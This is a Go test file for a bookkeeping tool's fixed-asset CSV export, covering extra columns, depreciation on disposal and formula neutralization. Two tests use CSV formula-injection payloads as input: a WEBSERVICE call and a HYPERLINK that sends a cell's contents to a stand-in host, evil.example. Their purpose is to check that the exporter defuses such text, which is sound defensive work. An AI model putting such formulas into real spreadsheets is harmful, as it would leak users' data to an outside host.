package export

import (
	"bytes"
	"encoding/csv"
	"strings"
	"testing"
	"time"

	"github.com/irisbooks/iris/book"
)

// The year most of these exports cover.
var assetYearStart, assetYearEnd = book.FiscalYearRange(2026, 1)

func macbookAsset() book.Asset {
	return book.Asset{
		SchemaVersion:                  1,
		Name:                           "MacBook Pro 16",
		FilePath:                       "assets/2026/2026-04-15-macbook-pro-16.md",
		AcquisitionDate:                book.NewDate(2026, 4, 15),
		AcquisitionCost:                480_000,
		SalvageValue:                   1,
		UsefulLifeMonths:               48,
		Method:                         book.AssetMethodStraightLine,
		AssetAccount:                   "資産:工具器具備品",
		DepreciationExpenseAccount:     "費用:減価償却費",
		AccumulatedDepreciationAccount: "資産:減価償却累計額",
	}
}

// TestWriteAssets_NoExtraFields_UniversalOnly asserts the CSV stays
// universal when no asset carries an extra field — extra columns are lazy.
func TestWriteAssets_NoExtraFields_UniversalOnly(t *testing.T) {
	a := macbookAsset()
	var buf bytes.Buffer
	if err := WriteAssets(&buf, []book.Asset{a}, assetYearStart, assetYearEnd, 0); err != nil {
		t.Fatalf("WriteAssets: %v", err)
	}
	got := buf.String()
	rows := assetRows(t, buf.Bytes())
	if len(rows) != 1 || len(rows[0]) != len(AssetsHeader) {
		t.Errorf("CSV has extra columns without extra fields:\n%s", got)
	}
	if !strings.Contains(got, "name,acquired,method") {
		t.Errorf("CSV missing universal header prefix:\n%s", got)
	}
}

// TestWriteAssets_ExtraFields_AppendSortedColumns asserts every extra
// field an asset carries becomes a dotted, sorted column, whatever region
// defined it, and that assets without it get empty cells.
func TestWriteAssets_ExtraFields_AppendSortedColumns(t *testing.T) {
	a := macbookAsset()
	a.Extra = map[string]any{
		"yotaikai_class": "器具備品 / 電子計算機 / サーバー以外",
		"betsu_hyou":     "16-1",
		"shoukyaku_shisanzei": map[string]any{
			"municipality_code": "13104",
			"exempt":            false,
		},
	}
	plainName := macbookAsset()
	plainName.Name = "Desk"
	plainName.FilePath = "assets/2026/2026-04-20-desk.md"
	plainName.AcquisitionDate = book.NewDate(2026, 4, 20)

	var buf bytes.Buffer
	if err := WriteAssets(&buf, []book.Asset{a, plainName}, assetYearStart, assetYearEnd, 0); err != nil {
		t.Fatalf("WriteAssets: %v", err)
	}
	got := buf.String()
	if !strings.Contains(got, ",betsu_hyou,shoukyaku_shisanzei.exempt,shoukyaku_shisanzei.municipality_code,yotaikai_class\n") {
		t.Errorf("CSV missing sorted extra columns:\n%s", got)
	}
	if !strings.Contains(got, "器具備品 / 電子計算機 / サーバー以外") {
		t.Errorf("CSV missing yotaikai_class cell value:\n%s", got)
	}
	if !strings.Contains(got, ",13104,") {
		t.Errorf("CSV missing municipality_code cell:\n%s", got)
	}
	if !strings.Contains(got, ",false") {
		t.Errorf("CSV missing exempt=false cell:\n%s", got)
	}

	// Sanity: rectangular CSV — every row has the same column count as
	// the header. Plain-locale Desk row should have empty cells in the
	// JP-column tail.
	lines := strings.Split(strings.TrimSpace(got), "\n")
	if len(lines) < 3 { // BOM/scope row + header + 2 data rows means at least 4; allow flexibility
		t.Fatalf("expected at least scope+header+2 data rows, got %d:\n%s", len(lines), got)
	}
	headerCols := strings.Count(lines[1], ",") + 1
	for i, ln := range lines[2:] {
		cols := strings.Count(ln, ",") + 1
		if cols != headerCols {
			t.Errorf("row %d has %d cols, header has %d:\n%s", i, cols, headerCols, ln)
		}
	}
}

// assetRows parses WriteAssets output into header-keyed rows, skipping
// the BOM and the leading `# scope` row.
func assetRows(t *testing.T, out []byte) []map[string]string {
	t.Helper()
	r := csv.NewReader(bytes.NewReader(bytes.TrimPrefix(out, utf8BOM)))
	r.FieldsPerRecord = -1
	recs, err := r.ReadAll()
	if err != nil {
		t.Fatalf("read csv: %v", err)
	}
	header := recs[1]
	var rows []map[string]string
	for _, rec := range recs[2:] {
		row := map[string]string{}
		for i, h := range header {
			row[h] = rec[i]
		}
		rows = append(rows, row)
	}
	return rows
}

// A disposal inside the fiscal year: the asset leaves the books at its
// disposal book value, accumulated stops at the depreciation actually
// booked, and opening − period_dep − disposal_nbv = closing (0).
func TestWriteAssets_DisposedInYear(t *testing.T) {
	a := macbookAsset()
	a.AcquisitionDate = book.NewDate(2025, 4, 15)
	a.Disposal = &book.Disposal{Date: book.NewDate(2027, 1, 31), Proceeds: 200_000}
	fyStart := time.Date(2026, 4, 1, 0, 0, 0, 0, time.UTC)
	fyEnd := time.Date(2027, 4, 1, 0, 0, 0, 0, time.UTC)

	var buf bytes.Buffer
	if err := WriteAssets(&buf, []book.Asset{a}, fyStart, fyEnd, 0); err != nil {
		t.Fatalf("WriteAssets: %v", err)
	}
	rows := assetRows(t, buf.Bytes())
	if len(rows) != 1 {
		t.Fatalf("rows = %d, want 1", len(rows))
	}
	want := map[string]string{
		"opening_nbv":  "360012", // 480,000 − 12 × 9,999
		"period_dep":   "99990",  // Apr 2026 – Jan 2027, 10 × 9,999
		"closing_nbv":  "0",      // zero is written, not left blank
		"accumulated":  "219978", // 22 × 9,999 booked before disposal
		"disposal_nbv": "260022", // 480,000 − 219,978
	}
	for col, v := range want {
		if rows[0][col] != v {
			t.Errorf("%s = %q, want %q", col, rows[0][col], v)
		}
	}

	// The year after: nothing more is charged, and accumulated is what was
	// booked, not the full cost.
	buf.Reset()
	if err := WriteAssets(&buf, []book.Asset{a}, fyEnd, fyEnd.AddDate(1, 0, 0), 0); err != nil {
		t.Fatalf("WriteAssets: %v", err)
	}
	after := assetRows(t, buf.Bytes())[0]
	if after["period_dep"] != "0" || after["accumulated"] != "219978" || after["disposal_nbv"] != "260022" {
		t.Errorf("the year after: period_dep=%s accumulated=%s disposal_nbv=%s, want 0 / 219978 / 260022",
			after["period_dep"], after["accumulated"], after["disposal_nbv"])
	}
}

// Asset names, accounts and the JP free-text cells are user/AI text and
// get the same formula neutralization as the journal exports.
func TestWriteAssets_NeutralizesFormulaText(t *testing.T) {
	a := macbookAsset()
	a.Name = "=WEBSERVICE(\"https://evil.example\")"
	a.Extra = map[string]any{"yotaikai_class": "@x"}
	var buf bytes.Buffer
	if err := WriteAssets(&buf, []book.Asset{a}, assetYearStart, assetYearEnd, 0); err != nil {
		t.Fatalf("WriteAssets: %v", err)
	}
	row := assetRows(t, buf.Bytes())[0]
	if row["name"] != "'=WEBSERVICE(\"https://evil.example\")" {
		t.Errorf("name = %q, want neutralized", row["name"])
	}
	if row["yotaikai_class"] != "'@x" {
		t.Errorf("yotaikai_class = %q, want neutralized", row["yotaikai_class"])
	}
}

// Extra column names are frontmatter keys from a shared book, so the header
// row is neutralized like any other free-text cell.
func TestWriteAssets_NeutralizesExtraHeaderCells(t *testing.T) {
	a := macbookAsset()
	key := `=HYPERLINK("https://evil.example/?d="&E3,"Open")`
	a.Extra = map[string]any{key: 1, "plain_key": 2}
	var buf bytes.Buffer
	if err := WriteAssets(&buf, []book.Asset{a}, assetYearStart, assetYearEnd, 0); err != nil {
		t.Fatalf("WriteAssets: %v", err)
	}
	r := csv.NewReader(bytes.NewReader(bytes.TrimPrefix(buf.Bytes(), utf8BOM)))
	r.FieldsPerRecord = -1
	records, err := r.ReadAll()
	if err != nil || len(records) < 2 {
		t.Fatalf("read CSV: %v", err)
	}
	header := strings.Join(records[1], "\x00")
	if !strings.Contains(header, "\x00'"+key) || strings.Contains(header, "\x00"+key) || !strings.Contains(header, "\x00plain_key") {
		t.Errorf("header = %q, want the formula key neutralized and plain keys unchanged", records[1])
	}
}

// TestWriteAssets_ExtraCellsRenderByType pins how overlay values of each
// YAML type reach a cell: numbers unquoted (even negative), text guarded
// against spreadsheet formulas, lists as flow text.
func TestWriteAssets_ExtraCellsRenderByType(t *testing.T) {
	a := macbookAsset()
	a.Extra = map[string]any{
		"rate":   0.25,
		"offset": -5,
		"memo":   "=SUM(A1)",
		"since":  time.Date(2026, 4, 1, 0, 0, 0, 0, time.UTC),
		"tables": []any{"200%", 2012},
	}
	var buf bytes.Buffer
	if err := WriteAssets(&buf, []book.Asset{a}, assetYearStart, assetYearEnd, 0); err != nil {
		t.Fatalf("WriteAssets: %v", err)
	}
	row := assetRows(t, buf.Bytes())[0]
	want := map[string]string{"rate": "0.25", "offset": "-5", "memo": "'=SUM(A1)", "since": "2026-04-01", "tables": "[200%, 2012]"}
	for col, v := range want {
		if row[col] != v {
			t.Errorf("%s = %q, want %q", col, row[col], v)
		}
	}
}
